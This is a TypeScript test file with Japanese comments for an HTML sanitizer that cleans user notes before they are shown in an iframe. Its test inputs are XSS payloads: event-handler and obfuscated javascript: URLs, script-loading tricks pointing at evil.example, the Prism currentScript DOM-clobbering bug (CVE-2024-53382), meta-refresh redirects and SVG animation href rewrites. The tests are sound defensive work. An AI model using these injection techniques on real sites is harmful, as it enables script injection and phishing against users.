// prepareNoteHtml の加工を、わざと作ったHTML（攻撃の書き方など）で確かめる。
// 本物のノートを加工できるかは、notes.test.ts の getNoteById のテストで確かめる。
import { describe, it, expect, beforeAll } from "vitest";
import * as cheerio from "cheerio";
import { prepareNoteHtml } from "@/lib/noteHtml";

// ノートが使っている Prism のフォルダ（サーバー名は含まない）。
// Prism のバージョンを上げるときは、ここと noteHtml.ts の PRISM_PATHS を直す
const PRISM_DIR = "/ajax/libs/prism/1.29.0";

// ---- 残る側のURL ----
// 残してよい Prism のURL。noteHtml.ts の PRISM_PATHS にファイルを足したら、
// ここと、下の HTML と、残る <script> の一覧（toEqual）にも足す
const PRISM_CORE_SRC = `https://cdnjs.cloudflare.com${PRISM_DIR}/components/prism-core.min.js`;
const PRISM_AUTOLOADER_SRC = `https://cdnjs.cloudflare.com${PRISM_DIR}/plugins/autoloader/prism-autoloader.min.js`;
const PRISM_LINE_NUMBERS_SRC = `https://cdnjs.cloudflare.com${PRISM_DIR}/plugins/line-numbers/prism-line-numbers.min.js`;
// ../ を処理すると、PRISM_CORE_SRC と同じ prism-core.min.js を指すURL。
// prepareNoteHtml が ../ を処理してから比べていれば残る（文字列のまま比べていると消える）
const TRAVERSAL_TO_PRISM_SRC = `https://cdnjs.cloudflare.com${PRISM_DIR}/plugins/../components/prism-core.min.js`;

// ---- 消える側のURL ----
// cdnjs ではない、ほかのサーバー
const OTHER_CDN_SRC = "https://cdn.example.com/other.min.js";
// ../ を処理すると、Prism ではない /ajax/libs/jquery/x.js を指すURL。
// prepareNoteHtml が ../ を処理してから比べていれば消える（先頭が Prism のフォルダなので、文字列の先頭だけで比べていると残る）
const TRAVERSAL_SRC = `https://cdnjs.cloudflare.com${PRISM_DIR}/components/../../../jquery/x.js`;
// パスは Prism と同じだが、名前が似ているだけの別のサーバー
const LOOKALIKE_HOST_SRC = `https://cdnjs.cloudflare.com.example.com${PRISM_DIR}/components/prism-core.min.js`;
// https ではなく http
const HTTP_PRISM_SRC = `http://cdnjs.cloudflare.com${PRISM_DIR}/components/prism-core.min.js`;
// // で始まる（読み込んだページに合わせて http か https になる）。基準のURLがないので URL として読めない
const PROTOCOL_RELATIVE_PRISM_SRC = `//cdnjs.cloudflare.com${PRISM_DIR}/components/prism-core.min.js`;
// ほかのバージョンの Prism（許可リストにないバージョン）
const OTHER_VERSION_PRISM_SRC =
  "https://cdnjs.cloudflare.com/ajax/libs/prism/1.20.0/components/prism-core.min.js";
// 同じバージョンでも、許可リストにないプラグイン（<pre data-jsonp="URL"> のURLをスクリプトとして読み込む）
const JSONP_PLUGIN_SRC = `https://cdnjs.cloudflare.com${PRISM_DIR}/plugins/jsonp-highlight/prism-jsonp-highlight.min.js`;

// 高さのスクリプト。prepareNoteHtml が body の末尾に足す
const NOTE_HEIGHT_SRC = "/note-height.js";

// 最初の describe で使う、本物のノートに近い形のHTML。
// 残るもの（Prism、リンクの文字）と消えるもの（ほかの <script>、on〜、リンクの href）を、わざと混ぜている。
// - Prism の core だけ head に置き、元の場所に残ることを確かめる
// - 最後の src のない <script> は、本物のノートにある Prism の設定と同じもの
const HTML = `<!DOCTYPE html>
<html lang="ja">
<head>
<meta charset="UTF-8">
<title>テスト</title>
<script src="${PRISM_CORE_SRC}"></script>
<script>console.log("head");</script>
</head>
<body onload="alert(1)">
<p>表示用の文字 <code>&lt;script&gt;</code> は残す</p>
<img src="a.png" alt="画像" onerror="alert(1)" OnClick="alert(1)">
<a id="normal" href="https://example.com/">ふつうのリンク</a>
<a id="plain-js" href="javascript:alert(1)">危ないリンク</a>
<script src="${PRISM_AUTOLOADER_SRC}"></script>
<script src="${PRISM_LINE_NUMBERS_SRC}"></script>
<script src="${OTHER_CDN_SRC}"></script>
<script src="${TRAVERSAL_SRC}"></script>
<script src="${TRAVERSAL_TO_PRISM_SRC}"></script>
<script src="${LOOKALIKE_HOST_SRC}"></script>
<script src="${HTTP_PRISM_SRC}"></script>
<script src="${PROTOCOL_RELATIVE_PRISM_SRC}"></script>
<script>
  Prism.plugins.autoloader.languages_path = "https://cdnjs.cloudflare.com${PRISM_DIR}/components/";
</script>
</body>
</html>
`;

/** prepareNoteHtml で加工してから、cheerio で読み込む */
const prepareAndLoad = (html: string) => cheerio.load(prepareNoteHtml(html));

/**
 * 加工したHTMLに残った <script> の src を、HTMLに出てくる順に配列にして返す（src がなければ undefined）。
 * どの <script> が残り、どれが消えたかを、一覧でまとめて確かめるのに使う
 */
const scriptSrcs = ($: cheerio.CheerioAPI) =>
  $("script")
    .toArray()
    .map((el) => $(el).attr("src"));

describe("prepareNoteHtml（本物のノートに近いHTML）", () => {
  let result: string;
  let $: cheerio.CheerioAPI;

  beforeAll(() => {
    result = prepareNoteHtml(HTML);
    $ = cheerio.load(result);
  });

  describe("<script> の扱い", () => {
    // 残った <script> の一覧が、ここに並べたものとぴったり同じかで確かめる。
    // 一覧ごと比べるので、ここにない <script> が1つでも残っていれば失敗する
    // （消えてほしいURLを1つずつ探すだけだと、思いつかなかった形で残ったものを見のがす）
    it("<script> は、「残る側のURL」の4つと高さのスクリプトだけが、HTMLに出てくる順に残る", () => {
      expect(scriptSrcs($)).toEqual([
        PRISM_CORE_SRC,
        PRISM_AUTOLOADER_SRC,
        PRISM_LINE_NUMBERS_SRC,
        TRAVERSAL_TO_PRISM_SRC,
        NOTE_HEIGHT_SRC,
      ]);
    });

    it("Prismの <script src> は、もとの場所（headとbody）に残す", () => {
      expect($(`head > script[src="${PRISM_CORE_SRC}"]`)).toHaveLength(1);
      expect($(`body > script[src="${PRISM_AUTOLOADER_SRC}"]`)).toHaveLength(1);
    });

    it("「消える側のURL」の <script src> は、どれも外す", () => {
      const srcs = scriptSrcs($);
      expect(srcs).not.toContain(OTHER_CDN_SRC);
      expect(srcs).not.toContain(TRAVERSAL_SRC);
      expect(srcs).not.toContain(LOOKALIKE_HOST_SRC);
      expect(srcs).not.toContain(HTTP_PRISM_SRC);
      expect(srcs).not.toContain(PROTOCOL_RELATIVE_PRISM_SRC);
    });

    it("元からある src のない <script>（Prismの設定も含む）は外す", () => {
      expect($("script:not([src])")).toHaveLength(0);
    });

    it("高さのスクリプト /note-height.js を1つだけ足し、bodyの最後の要素になる", () => {
      const heightScripts = $(`script[src="${NOTE_HEIGHT_SRC}"]`);
      expect(heightScripts).toHaveLength(1);
      expect($("body").children().last().is(heightScripts)).toBe(true);
    });
  });

  describe("on〜 属性とリンクの扱い", () => {
    // OnClick のような大文字の属性名は、HTML を読み込んだ時点で小文字（onclick）になる
    it("on〜 の属性は、大文字で書いてあっても外す", () => {
      expect($("body").attr("onload")).toBeUndefined();
      const img = $("img");
      expect(img.attr("onerror")).toBeUndefined();
      expect(img.attr("onclick")).toBeUndefined();
    });

    it("on〜 以外の属性は残す", () => {
      expect($("img").attr("src")).toBe("a.png");
      expect($("img").attr("alt")).toBe("画像");
    });

    // クリックすると iframe の中が別のページに切り替わり、ノートが見えなくなるため。
    // <a> のままだと、ノートの CSS でリンクの見た目が残るので、<span> にする
    it("リンクは、javascript: のものもふつうのものも、href のない <span> になり、文字は残る", () => {
      expect($("a")).toHaveLength(0);
      for (const [id, text] of [
        ["normal", "ふつうのリンク"],
        ["plain-js", "危ないリンク"],
      ]) {
        const span = $(`span#${id}`);
        expect(span).toHaveLength(1);
        expect(span.attr("href")).toBeUndefined();
        expect(span.text()).toBe(text);
      }
    });
  });

  describe("危なくないものは消さない（本文の文字と <!DOCTYPE html>）", () => {
    it("本文に書いた「<script>」という文字は消さない", () => {
      expect(result).toContain("<code>&lt;script&gt;</code>");
    });

    it("<!DOCTYPE html> は残す", () => {
      expect(result.startsWith("<!DOCTYPE html>")).toBe(true);
    });
  });
});

describe("prepareNoteHtml（Prism の <script> を踏み台にする書き方）", () => {
  // 許すのは、ノートが使っているバージョン（PRISM_DIR）の3つのファイルだけ。
  // フォルダごと許すと、jsonp-highlight のように、<pre data-jsonp="URL"> のURLを
  // スクリプトとして読み込むプラグインまで使えてしまう
  it("ほかのバージョンの Prism と、同じバージョンでも許していないプラグインは外す", () => {
    const $ = prepareAndLoad(
      `<script src="${OTHER_VERSION_PRISM_SRC}"></script>` +
        `<script src="${JSONP_PLUGIN_SRC}"></script>`,
    );
    expect(scriptSrcs($)).toEqual([NOTE_HEIGHT_SRC]);
  });

  // Prism は自分の <script> の属性を読んで動きを変える。たとえば autoloader は、
  // data-autoloader-path に書いた場所から言語ファイルを読み込む（別のサーバーも指定できる）。
  // 危ない属性を1つずつ探さずに、src 以外は全部消す。type のような危なくない属性も消えることを確かめる
  it("残した Prism の <script> は、src 以外の属性（data-autoloader-path や on〜 など）を外す", () => {
    const $ = prepareAndLoad(
      `<script src="${PRISM_AUTOLOADER_SRC}" data-autoloader-path="https://evil.example/" type="module" onload="alert(1)"></script>`,
    );
    const script = $(`script[src="${PRISM_AUTOLOADER_SRC}"]`);
    expect(script).toHaveLength(1);
    expect(Object.keys(script.attr() ?? {})).toEqual(["src"]);
  });

  it("<svg> の中の <script> は、src が Prism でも外す（src ではなく href から読み込むため）", () => {
    const $ = prepareAndLoad(
      `<svg><script src="${PRISM_CORE_SRC}" href="https://evil.example/x.js"></script></svg>`,
    );
    expect(scriptSrcs($)).toEqual([NOTE_HEIGHT_SRC]);
  });

  // Prism の autoloader は、data-dependencies の値をそのままファイル名にして読み込む。
  // ../ を混ぜると、cdnjs にあるほかのライブラリ（AngularJS など）を読み込ませられる。
  // data-autoloader-path も、<script> 以外のタグに付いていたら消す（念のため、どのタグからも消す）
  it("data-dependencies と data-autoloader-path は、どのタグからも外す", () => {
    const $ = prepareAndLoad(
      `<pre data-dependencies="../../../angular.js/1.8.3/angular" data-autoloader-path="https://evil.example/"><code class="language-js" data-dependencies="x">x</code></pre>`,
    );
    expect($("[data-dependencies]")).toHaveLength(0);
    expect($("[data-autoloader-path]")).toHaveLength(0);
    // タグとほかの属性は残す
    expect($("pre")).toHaveLength(1);
    expect($("code").attr("class")).toBe("language-js");
  });

  // name の付いた img と form は、document の値を上書きできる。
  // name="currentScript" と書くと、Prism の autoloader がその img を自分の <script> と思い込み、
  // img の src のサーバーからスクリプトを読み込んでしまう（Prism 1.29.0 の不具合 CVE-2024-53382）。
  // input や meta の name は上書きに使えないので残す
  it("img と form の name は外し、ほかのタグの name は残す", () => {
    const $ = prepareAndLoad(
      `<img name="currentScript" src="https://evil.example/x.js"><form name="currentScript"><input name="q"></form><meta name="viewport" content="width=device-width">`,
    );
    // タグごと消して name をなくしたのではなく、name だけを外したことを確かめる
    expect($("img")).toHaveLength(1);
    expect($("img").attr("name")).toBeUndefined();
    expect($("form")).toHaveLength(1);
    expect($("form").attr("name")).toBeUndefined();
    expect($("input").attr("name")).toBe("q");
    expect($("meta").attr("name")).toBe("viewport");
  });
});

describe("prepareNoteHtml（<script> を探すだけでは防げない書き方）", () => {
  // cheerio では <style> の el.type が "tag" ではなく "style" になる。
  // prepareNoteHtml が el.type === "tag" でタグを絞っていると、<style> が調べられず、on〜 が残ってしまう
  it("<style> に付いた on〜 属性も外し、<style> 自体は残す", () => {
    const $ = prepareAndLoad(
      `<style onload="alert(1)">p { color: red; }</style>`,
    );
    expect($("style")).toHaveLength(1);
    expect($("style").attr("onload")).toBeUndefined();
  });

  // ブラウザは URL の先頭の空白やタブを飛ばし、大文字と小文字も区別しないので、
  // " JaVa<タブ>Script:" も javascript: として動く。2つ目の img でそれを確かめる
  it("src / action / formaction / xlink:href の javascript: も、書き方を変えていても外し、タグとふつうのURLは残す", () => {
    const html = prepareNoteHtml(
      `<img src="javascript:alert(1)">` +
        `<img src=" JaVa&#9;Script:alert(1)">` +
        `<form action="javascript:alert(1)"><button formaction="javascript:alert(1)">送信</button></form>` +
        `<svg><a xlink:href="javascript:alert(1)"><text y="20">x</text></a></svg>` +
        `<form action="https://example.com/"></form>`,
    );
    // cheerio は xlink:href を attribs の href としてしまうので、attr("xlink:href") では確かめられない。
    // 書き出したHTMLに javascript: が1つも残っていないことで、まとめて確かめる
    expect(html).not.toContain("javascript:");
    // タグごと消したり、値を書き換えたりして javascript: をなくしたのではなく、
    // タグは残したまま、属性だけを外したことを確かめる
    const $ = cheerio.load(html);
    expect($("img")).toHaveLength(2);
    expect($("img").eq(0).attr("src")).toBeUndefined();
    expect($("img").eq(1).attr("src")).toBeUndefined();
    expect($("form")).toHaveLength(2);
    expect($("form").eq(0).attr("action")).toBeUndefined();
    expect($("button")).toHaveLength(1);
    expect($("button").attr("formaction")).toBeUndefined();
    expect($("svg a")).toHaveLength(1);
    // xlink:href は attribs の href に入っている
    expect($("svg a").get(0)?.attribs.href).toBeUndefined();
    expect($("form").eq(1).attr("action")).toBe("https://example.com/");
  });

  // 本物のノートには、ほかのノートへの相対リンクもある。
  // srcdoc の iframe では、相対リンクもページ内の #… へのリンクも、親の画面のURLを基準にする。
  // そのため押すと、iframe の中にアプリの別のページや親の画面そのものが開いてしまう。
  // SVG の <a> は <span> にすると表示が崩れるので、<a> のまま href だけを外す
  it("相対リンク・ページ内リンクは <span> になり、<area> と SVG の <a> は href だけを外す。どれも文字は残る", () => {
    const html = prepareNoteHtml(
      `<a id="relative" href="other-note.html">ほかのノート</a>` +
        `<a id="hash" href="#section">見出しへ</a>` +
        `<map name="m"><area id="area" href="https://example.com/" alt="領域"></map>` +
        `<svg><a xlink:href="https://example.com/"><text y="20">x</text></a></svg>` +
        `<svg><a href="https://example.com/"><text y="20">y</text></a></svg>`,
    );
    // xlink:href は attr("xlink:href") では確かめられないので、書き出したHTMLにURLが残っていないことで確かめる
    expect(html).not.toContain("example.com");
    const $ = cheerio.load(html);
    expect($("[href]")).toHaveLength(0);
    expect($("span#relative").text()).toBe("ほかのノート");
    expect($("span#hash").text()).toBe("見出しへ");
    expect($("#area")).toHaveLength(1);
    expect($("svg a")).toHaveLength(2);
    expect($("svg text").text()).toBe("xy");
  });

  // <base href="…"> は、ページの中の相対URLの起点を変える。
  // prepareNoteHtml が足す /note-height.js も相対URLなので、残すと https://evil.example/note-height.js を読みに行く
  it("<base> は外す（高さのスクリプトを別のサーバーから読ませないため）", () => {
    const $ = prepareAndLoad(
      `<html><head><base href="https://evil.example/"></head><body></body></html>`,
    );
    expect($("base")).toHaveLength(0);
  });

  // iframe / object / embed は、中に別のページを開ける。srcdoc や data: のURLに書いたスクリプトは
  // $("script") で探しても見つからないので、タグごと消す。
  // prepareNoteHtml は frame も消すが、ここでは試さない。<frame> は <frameset> の外に書くと、
  // prepareNoteHtml が消すより前に、HTML を読み込んだ時点で捨てられてしまうため
  it("iframe / object / embed は外す", () => {
    const $ = prepareAndLoad(
      `<iframe srcdoc="<script>alert(1)</script>"></iframe>` +
        `<iframe src="data:text/html,<script>alert(1)</script>"></iframe>` +
        `<object data="javascript:alert(1)"></object>` +
        `<embed src="https://evil.example/">`,
    );
    expect($("iframe, object, embed")).toHaveLength(0);
  });

  // <meta http-equiv="refresh" content="0;url=…"> は、開いた瞬間に iframe の中身を別のページに切り替える
  // （偽のログイン画面を出すなどに使える）。ブラウザは http-equiv の大文字小文字を区別しないので、
  // REFRESH も消す。前後に空白がある " Refresh " はブラウザでは効かないが、念のため消す
  it('ページを切り替える <meta http-equiv="refresh"> は外し、ほかの <meta> は残す', () => {
    const $ = prepareAndLoad(
      `<html><head><meta charset="UTF-8"><meta http-equiv="content-type" content="text/html; charset=UTF-8"><meta http-equiv="REFRESH" content="0;url=https://evil.example/"><meta http-equiv=" Refresh " content="0;url=https://evil.example/"></head><body></body></html>`,
    );
    expect(
      $("meta[http-equiv]")
        .toArray()
        .map((el) => $(el).attr("http-equiv")),
    ).toEqual(["content-type"]);
    expect($("meta[charset]")).toHaveLength(1);
  });

  // SVG のアニメーションのタグ（set / animate など）は、表示した後で、ほかのタグの属性を書き換えられる。
  // attributeName="href" to="javascript:…" と書くと、リンクの href を後から javascript: にできる。
  // animateMotion のように大文字が混ざった名前も、小文字にそろえてから比べていることを確かめる
  it("SVG のアニメーションのタグは、大文字が混ざった名前でも外し、ほかの SVG は残す", () => {
    const $ = prepareAndLoad(
      `<svg><a><set attributeName="href" to="javascript:alert(1)"/><animate attributeName="href" values="javascript:alert(1)"/><animateMotion dur="1s"/><animateTransform attributeName="transform"/><text y="20">x</text></a></svg>`,
    );
    expect(
      $("svg *")
        .toArray()
        .map((el) => el.tagName),
    ).toEqual(["a", "text"]);
    expect($("svg text").text()).toBe("x");
  });
});

describe("prepareNoteHtml（すでに高さのスクリプトが入っているHTML）", () => {
  // ノートに /note-height.js が書いてあっても、Prism ではないので一度消え、
  // prepareNoteHtml が body の末尾に足す1つだけになる（2回動いて、高さを2回送ることがない）
  it("高さのスクリプトは1つだけになり、bodyの最後の要素になる", () => {
    const html = `<!DOCTYPE html><html><head><script src="${NOTE_HEIGHT_SRC}"></script></head><body><p>本文</p><script src="${NOTE_HEIGHT_SRC}"></script></body></html>`;
    const $ = prepareAndLoad(html);

    const heightScripts = $(`script[src="${NOTE_HEIGHT_SRC}"]`);
    expect(heightScripts).toHaveLength(1);
    expect($("body").children().last().is(heightScripts)).toBe(true);
  });
});
